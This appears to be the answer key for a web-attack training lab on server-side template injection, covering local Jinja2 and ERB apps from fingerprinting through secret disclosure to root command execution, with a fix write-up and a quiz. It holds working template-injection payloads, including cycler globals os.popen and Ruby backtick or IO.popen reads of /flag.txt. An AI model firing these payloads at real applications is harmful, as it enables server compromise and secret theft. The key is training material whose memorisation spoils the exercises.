# Answers: Server-Side Template Injection (SSTI)

Course: WEB-200 (Web Attacks with Kali Linux) · Module 09 · Level 200 (OSWA)

Full worked solutions for the lab in `../lab/`. The Jinja app is at `http://127.0.0.1:8090`, the ERB
app at `http://127.0.0.1:8091`. Output below is representative; UID lines and exact error text vary by
image build.

Payloads are shown in their readable form and, where it matters, URL-encoded as sent on the wire
(`{`=`%7B`, `}`=`%7D`, space=`%20`, `'`=`%27`). Two runnable helpers are provided:

- `exploit/jinja_ssti.sh [url]` — the whole Jinja2 chain, detect → RCE.
- `exploit/erb_ssti.sh [url]` — the whole ERB chain.
- `exploit/find_subclass.py` — demonstrates finding the MRO subclass index locally (Exercise 5 note).

```bash
cd answers/exploit
./jinja_ssti.sh          # http://127.0.0.1:8090
./erb_ssti.sh            # http://127.0.0.1:8091
```

---

## Exercise 1 — Detect: template sink vs reflection

Send the polyglot and compare to benign input:

```bash
# benign
curl -s -o /dev/null -w "HTTP %{http_code}\n" 'http://127.0.0.1:8090/greet?name=hello'
# HTTP 200   -> "<h2>Hello hello, enjoy your card!</h2>"

# polyglot  ${{<%[%'"}}%\   (URL-encoded)
curl -s -o /dev/null -w "HTTP %{http_code}\n" \
  "http://127.0.0.1:8090/greet?name=%24%7B%7B%3C%25%5B%25%27%22%7D%7D%25%5C"
# HTTP 500
```

Benign input renders fine (200); the polyglot throws **HTTP 500**. The server-side application log
confirms *why*:

```
jinja2.exceptions.TemplateSyntaxError: unexpected '<'
```

**Reasoning.** A field that merely reflects input would echo the polyglot verbatim with a 200. Instead
the malformed expression crashed a **template parser** on the server — the input is being *compiled as a
template*, not echoed. That is the defining difference from reflected XSS: XSS would run in your browser
and never produce a server-side template exception. (Flask returns a generic 500 page because debug mode
is off; the engine name shows in the app log. With debug on, the traceback would be in the HTTP
response — a second, worse, information-disclosure bug.)

**Success:** polyglot → 500 (vs 200 for benign), traced to a `jinja2 TemplateSyntaxError`.

## Exercise 2 — Fingerprint the engine

Jinja app:

```bash
curl -s 'http://127.0.0.1:8090/greet?name=%7B%7B7*7%7D%7D'        # {{7*7}}
# <h2>Hello 49, enjoy your card!</h2>
curl -s 'http://127.0.0.1:8090/greet?name=%7B%7B7*%277%27%7D%7D'  # {{7*'7'}}
# <h2>Hello 7777777, enjoy your card!</h2>
```

`{{7*7}}` → `49` narrows it to the `{{ }}` family (Jinja2/Twig/Nunjucks). `{{7*'7'}}` → `7777777` is the
Python tell: `int * str` repeats the string, which PHP (Twig) would instead coerce to `49`. **Engine:
Jinja2 (Python/Flask).** Confirming error string from Exercise 1: `jinja2.exceptions.TemplateSyntaxError`.

ERB app — run the differentials across delimiters:

```bash
curl -s 'http://127.0.0.1:8091/greet?name=%7B%7B7*7%7D%7D'          # {{7*7}}
# <h2>Hello {{7*7}}, enjoy your card!</h2>        <- returned LITERALLY (not Jinja/Twig)
curl -s 'http://127.0.0.1:8091/greet?name=%3C%25%3D%207*7%20%25%3E' # <%= 7*7 %>
# <h2>Hello 49, enjoy your card!</h2>             <- ERB/EJS family
curl -s "http://127.0.0.1:8091/greet?name=%3C%25%3D%207*%277%27%20%25%3E"  # <%= 7*'7' %>
# <pre>ERB error: TypeError: String can't be coerced into Integer</pre>
```

`{{7*7}}` is echoed literally while `<%= 7*7 %>` evaluates to `49` → the `<% %>` family (ERB/EJS). The
`7*'7'` coercion **TypeError** is a Ruby runtime error (EJS/JavaScript would not raise this) →
**Engine: ERB (Ruby).**

**Success:** Jinja app = Jinja2 (`{{7*7}}`=49 and `{{7*'7'}}`=7777777); ERB app = ERB (`{{7*7}}` literal,
`<%= 7*7 %>`=49, Ruby TypeError on `7*'7'`).

## Exercise 3 — Evaluate: prove server-side expression execution

Supply expressions whose results you could not have typed directly:

```bash
# Jinja: arithmetic + a string op
curl -s 'http://127.0.0.1:8090/greet?name=%7B%7B191*7%7D%7D'
# <h2>Hello 1337, enjoy your card!</h2>
curl -s "http://127.0.0.1:8090/greet?name=%7B%7B'ab'*3%7D%7D"      # {{'ab'*3}}
# <h2>Hello ababab, enjoy your card!</h2>

# ERB
curl -s 'http://127.0.0.1:8091/greet?name=%3C%25%3D%20191*7%20%25%3E'   # <%= 191*7 %>
# <h2>Hello 1337, enjoy your card!</h2>
```

The server returned `1337` and `ababab` — values it had to *compute*. Both engines evaluate
attacker-supplied expressions. **Success:** computed (not echoed) results from both apps.

## Exercise 4 — Read the planted server-side secret (no RCE)

**Jinja app — the Flask `config` object is in every template context:**

```bash
curl -s "http://127.0.0.1:8090/greet?name=%7B%7Bconfig%5B%27LAB_SECRET%27%5D%7D%7D"  # {{config['LAB_SECRET']}}
# <h2>Hello JINJA-LAB{fl4sk_c0nfig_0bject_l3aked}, enjoy your card!</h2>

# bonus: the whole config, incl. the Flask signing key
curl -s "http://127.0.0.1:8090/greet?name=%7B%7Bconfig%7D%7D"                         # {{config}}
curl -s "http://127.0.0.1:8090/greet?name=%7B%7Bconfig%5B%27SECRET_KEY%27%5D%7D%7D"   # {{config['SECRET_KEY']}}
# <h2>Hello do-not-reuse-this-lab-signing-key, enjoy your card!</h2>
```

**ERB app — read the Ruby constant directly:**

```bash
curl -s 'http://127.0.0.1:8091/greet?name=%3C%25%3D%20LAB_SECRET%20%25%3E'            # <%= LAB_SECRET %>
# <h2>Hello ERB-LAB{ruby_c0nstant_l3aked}, enjoy your card!</h2>
```

**Reasoning.** This is *information disclosure*: you read data the template context exposed (`config`
in Flask, a top-level constant in Ruby). It did not run an OS command — leaking `SECRET_KEY` would let
you forge Flask session cookies, but proving RCE is a separate step (Exercises 5–6).

**Success:** `JINJA-LAB{fl4sk_c0nfig_0bject_l3aked}` via `config`, and `ERB-LAB{ruby_c0nstant_l3aked}`
via the constant.

## Exercise 5 — Traverse to `os` and run a command (Jinja)

**Walk the object graph explicitly (teaches the mechanism):**

```bash
curl -s "http://127.0.0.1:8090/greet?name=%7B%7B''.__class__%7D%7D"
# <h2>Hello <class 'str'>, ...
curl -s "http://127.0.0.1:8090/greet?name=%7B%7B''.__class__.__mro__%5B1%5D%7D%7D"   # __mro__[1]
# <h2>Hello <class 'object'>, ...     (the base of everything)
```

From `object` you could call `.__subclasses__()` and index to `subprocess.Popen` / `os._wrap_close` /
`warnings.catch_warnings`. The catch is that the **index is not stable** — it depends on the Python
build and which modules are loaded. The brittle form looks like:

```
{{ ''.__class__.__mro__[1].__subclasses__()[IDX]('id',shell=True,stdout=-1).communicate() }}
```

`exploit/find_subclass.py` shows how you would *enumerate* the list to discover `IDX` at runtime instead
of guessing it:

```bash
python3 exploit/find_subclass.py
# [N] subprocess.Popen  os-reachable=True
# ...
```

**The robust, index-free gadget** uses a Jinja2 global (`cycler`, `lipsum`, …) that lives in
`jinja2.utils`, a module that does `import os`:

```bash
curl -s "http://127.0.0.1:8090/greet?name=%7B%7Bcycler.__init__.__globals__.os%7D%7D"
# <h2>Hello <module 'os' (frozen)>, ...

curl -s "http://127.0.0.1:8090/greet?name=%7B%7Bcycler.__init__.__globals__.os.popen('id').read()%7D%7D"
# <h2>Hello uid=0(root) gid=0(root) groups=0(root),... , enjoy your card!</h2>
```

**Reasoning.** `cycler` is a Jinja2 global → `cycler.__init__.__globals__` is the module namespace of
`jinja2.utils` → `.os` is the imported `os` module → `.popen(cmd).read()` returns the command's stdout
straight into the page. No subclass index needed; stable across Python builds that ship this Jinja2.
(`lipsum.__globals__.os.popen('id').read()` is an equivalent route.)

**Success:** the template prints `<class 'object'>` and `<module 'os' ...>`, and `/greet` returns the
output of `id` (UID 0 in this container).

## Exercise 6 — Capstone: RCE flag on both engines + the fix

**Jinja app:**

```bash
curl -s "http://127.0.0.1:8090/greet?name=%7B%7Bcycler.__init__.__globals__.os.popen('cat%20/flag.txt').read()%7D%7D"
# <h2>Hello JINJA-LAB{rce_via_cycler_globals_os_popen}
# , enjoy your card!</h2>
```

**ERB app — Ruby gives command execution with no object-graph climb:**

```bash
# backtick runs a command and returns stdout
curl -s "http://127.0.0.1:8091/greet?name=%3C%25%3D%20%60cat%20%2Fflag.txt%60%20%25%3E"   # <%= `cat /flag.txt` %>
# <h2>Hello ERB-LAB{rce_via_ruby_backticks}
# , enjoy your card!</h2>

# equivalents:
curl -s "http://127.0.0.1:8091/greet?name=%3C%25%3D%20File.read('%2Fflag.txt')%20%25%3E"      # <%= File.read('/flag.txt') %>
curl -s "http://127.0.0.1:8091/greet?name=%3C%25%3D%20IO.popen('cat%20%2Fflag.txt').read%20%25%3E" # <%= IO.popen('cat /flag.txt').read %>
```

Flags: `JINJA-LAB{rce_via_cycler_globals_os_popen}` and `ERB-LAB{rce_via_ruby_backticks}`. Note these
are the **flag files** read via command execution, distinct from the Exercise 4 *config/constant*
secrets — proof you reached code execution, not just data disclosure.

**Example finding (what the capstone asks you to write):**

> The `GET /greet?name=` endpoint on both services is vulnerable to Server-Side Template Injection. The
> root cause is identical: the application concatenates the untrusted `name` parameter directly into the
> *template source* before rendering (`render_template_string("<h2>Hello " + name + ...)` in Flask;
> `ERB.new("...Hello " + name + "...").result(binding)` in Ruby), so attacker-supplied template
> expressions are compiled and executed server-side. I demonstrated information disclosure (reading the
> Flask `config`/`SECRET_KEY` and a Ruby constant) and full remote code execution as root (`id`, and
> reading `/flag.txt`) on both containers. **Fix:** pass user input as *bound data* to a constant
> template — `render_template_string("<h2>Hello {{ name }}</h2>", name=name)` /
> `ERB.new("...<%= name %>...").result(binding)` — never build the template string from request input.
> Defence in depth: render any genuinely user-supplied templates only in a sandboxed (`SandboxedEnvironment`)
> or logic-less engine, allowlist the `name` characters, and run the renderer as a non-root,
> network-isolated, read-only-filesystem process so a residual bug yields nothing useful.

**Success:** both flag files recovered via RCE, plus a finding that names the structural fix and one
defence-in-depth control.

---

## Self-check quiz

1. In one sentence, what single coding mistake turns a safe template render into SSTI?
2. You send `{{7*7}}` and the page returns the literal text `{{7*7}}` with HTTP 200. Does that rule out
   SSTI? What do you try next?
3. `{{7*7}}` returns `49`. What does `{{7*'7'}}` tell you, and how does its result separate Jinja2 from
   Twig?
4. Why is SSTI so much more dangerous than reflected XSS, given both start as "my input came back"?
5. In a Flask/Jinja2 SSTI, how can you often read application secrets with *no* object traversal, and
   why does that work?
6. Why is the payload `{{ ''.__class__.__mro__[1].__subclasses__()[396](...) }}` unreliable, and what
   is a more robust alternative in this lab's Jinja2?
7. Explain, step by step, why `{{ cycler.__init__.__globals__.os.popen('id').read() }}` yields command
   output.
8. Give an ERB payload that reads `/flag.txt` *without* spawning a shell, and one that *does* run a
   shell command.
9. Name two engines where `{{7*7}}` does **not** evaluate to `49`, and say why for each.
10. What is the single most effective *structural* fix for SSTI, and name two defence-in-depth controls
    that do **not** replace it.

### Answers

1. The developer builds the **template string itself out of user input** (concatenation / f-string /
   `.format()`) and then renders it, so the input is parsed as template *code* rather than passed as
   *data* to a fixed template.
2. No — it only rules out the `{{ }}` engines being active on that field. Try the other delimiter
   families: `${7*7}` (Freemarker/Velocity/EL), `<%= 7*7 %>` (ERB/EJS), `#{7*7}` (Pug), and the polyglot
   probe to force a parser error. A verbatim `{{7*7}}` with 200 is also consistent with plain
   reflection/XSS, which you confirm separately.
3. `{{7*'7'}}` tests `int * str`. **Jinja2 (Python)** returns `7777777` (string repetition); **Twig
   (PHP)** coerces `'7'`→`7` and returns `49`. So `7777777` ⇒ Jinja2, `49` (with `{{7*7}}` also 49) ⇒
   Twig.
4. XSS executes attacker JavaScript in the **victim's browser**; SSTI executes attacker expressions in
   the **server** process, in the host language (Python/Ruby/Java). That reaches server files, secrets,
   and typically OS command execution — compromise of the server, not just a user session.
5. In Flask, the `config` object is injected into every template context, so `{{ config }}` /
   `{{ config['SECRET_KEY'] }}` dumps application configuration (including the session-signing key)
   directly — no `__class__`/`__globals__` traversal required, because the sensitive object is already a
   named variable in scope.
6. The index into `object.__subclasses__()` depends on the Python build and which modules are loaded, so
   a hardcoded index breaks across environments. The robust alternative is a gadget needing no index:
   `{{ cycler.__init__.__globals__.os.popen('id').read() }}` (a Jinja2 global whose module imports
   `os`), or enumerate the subclass list at runtime to find the correct index.
7. `cycler` is a built-in Jinja2 global (a class in `jinja2.utils`). `cycler.__init__` is its
   constructor function; `.__globals__` is the global namespace of the `jinja2.utils` module, which does
   `import os`; `.os` therefore resolves to the `os` module; `.popen('id')` runs the command and `.read()`
   returns its stdout, which Jinja renders into the response.
8. Without a shell: `<%= File.read('/flag.txt') %>` (direct Ruby file read). With a shell:
   `` <%= `cat /flag.txt` %> `` or `<%= IO.popen('cat /flag.txt').read %>` (or `system('...')`, whose
   output goes to the server's stdout).
9. **Handlebars** — it is deliberately *logic-less*: `{{7*7}}` is treated as a helper/property lookup,
   not an expression, so it evaluates to empty, not 49. **Freemarker/Velocity (and JSP EL)** — they use
   `${7*7}`, not `{{ }}`, so `{{7*7}}` is just text. (ERB is a third: it uses `<%= %>`.)
10. Structural fix: **never construct the template from user input** — keep the template constant and
    pass user input as a bound variable (`render_template_string("Hello {{ name }}", name=name)`).
    Defence-in-depth (do not replace it): a sandboxed (`SandboxedEnvironment`) or logic-less engine for
    genuinely user-supplied templates; input allowlisting/validation; least-privilege, network-isolated,
    read-only-filesystem rendering; and WAF/log signatures for gadget strings (`__class__`, `__globals__`,
    `cycler.__init__`, `<%=` with backticks).
